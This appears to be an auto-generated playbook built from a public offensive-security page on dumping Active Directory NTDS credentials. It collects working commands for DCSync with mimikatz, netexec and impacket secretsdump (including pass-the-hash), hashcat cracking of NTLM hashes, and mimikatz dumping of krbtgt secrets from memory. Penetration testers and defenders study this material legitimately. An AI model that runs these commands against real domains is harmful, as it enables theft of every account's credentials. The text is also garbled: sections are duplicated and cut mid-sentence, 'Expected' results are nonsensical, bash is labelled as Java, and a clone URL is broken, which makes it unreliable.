# Active Directory - NTDS Dumping

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9A004060850C2B9C`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/ad-adds-ntds-dumping.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adds-ntds-dumping.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

DCSync is a technique used by attackers to obtain sensitive information, including password hashes, from a domain controller in an Active Directory environment. Any member of Administrators, Domain Admins, or Enterprise Admins as well as Domain Controller computer accounts are able to run DCSync to pull password data. DCSync only one user mimikatz# lsadump::dcsync /domain:htb.local /user:krbtgt DCSync all users of the domain mimikatz# lsadump::dcsync /domain:htb.local /all /csv netexec smb {target_ip} -u 'username' -p 'password' --ntds netexec smb {target_ip} -u 'username' -p 'password' --ntds drsuapi :warning: OPSEC NOTE: Replication is always done between 2 Computers. Doing a DCSync from a

## Concept

DCSync is a technique used by attackers to obtain sensitive information, including password hashes, from a domain controller in an Active Directory environment. Any member of Administrators, Domain Admins, or Enterprise Admins as well as Domain Controller computer accounts are able to run DCSync to pull password data. DCSync only one user mimikatz# lsadump::dcsync /domain:htb.local /user:krbtgt DCSync all users of the domain mimikatz# lsadump::dcsync /domain:htb.local /all /csv netexec smb {target_ip} -u 'username' -p 'password' --ntds netexec smb {target_ip} -u 'username' -p 'password' --ntds drsuapi :warning: OPSEC NOTE: Replication is always done between 2 Computers. Doing a DCSync from a

## Objective

Reproduce the documented solution for Active Directory - NTDS Dumping and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Extract hashes from ntds.dit
- Extract hashes from ntds.dit (command 2)
- Crack NTLM hashes with hashcat
- Extract hashes from memory

## Tools

python, file, volatility, hashcat, git, crackmapexec, impacket

## Phases

### exfiltration: Extract hashes from ntds.dit

Then you need to use impacket/secretsdump to extract the hashes, use the LOCAL options to use it on a retrieved ntds.dit secretsdump also works remotely pwd-last-set: Shows pwdLastSet attribute for each NTDS.DIT account. user-status: Display whether or not the user is disabled.

```java
secretsdump.py -system /root/SYSTEM -ntds /root/ntds.dit LOCAL
```

**Expected:** Shows pwdLastSet attribute for each NTDS.

### exfiltration: Extract hashes from ntds.dit (command 2)

Then you need to use impacket/secretsdump to extract the hashes, use the LOCAL options to use it on a retrieved ntds.dit secretsdump also works remotely pwd-last-set: Shows pwdLastSet attribute for each NTDS.DIT account. user-status: Display whether or not the user is disabled.

```java
./secretsdump.py -dc-ip IP AD\administrator@domain -use-vss -pwd-last-set -user-status 
./secretsdump.py -hashes aad3b435b51404eeaad3b435b51404ee:0f49aab58dd8fb314e268c4c6a65dfc9 -just-dc PENTESTLAB/dc\$@{target_ip}
```

**Expected:** Shows pwdLastSet attribute for each NTDS.

### analysis: Crack NTLM hashes with hashcat

Useful when you want to have the clear text password or when you need to make stats about weak passwords. Recommended wordlists: Rockyou.txt Have I Been Pwned founds) Weakpass.com Read More at Methodology and Resources/Hash Cracking.md :warning: If the password is not a confidential data (challenges/ctf), you can use online "cracker" like : hashmob.net crackstation.net hashes.com

```bash
# Basic wordlist
# (-O) will Optimize for 32 characters or less passwords
# (-w 4) will set the workload to "Insane"
hashcat64.exe -m 1000 -w 4 -O -a 0 -o pathtopotfile pathtohashes pathtodico -r myrules.rule --opencl-device-types 1,2

# Generate a custom mask based on a wordlist
git clone https://github.com/iphelix/pack/blob/master/README
python2 statsgen.py ../hashcat.potfile -o hashcat.mask
python2 maskgen.py hashcat.mask --targettime 3600 --optindex -q -o hashcat_1H.hcmask
```

### exfiltration: Extract hashes from memory

Dumps credential data in an Active Directory domain when run on a Domain Controller. :warning: Requires administrator access with debug privilege or NT-AUTHORITY\SYSTEM account.

```bash
mimikatz> privilege::debug
mimikatz> sekurlsa::krbtgt
mimikatz> lsadump::lsa /inject /name:krbtgt
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/ad-adds-ntds-dumping.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adds-ntds-dumping.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
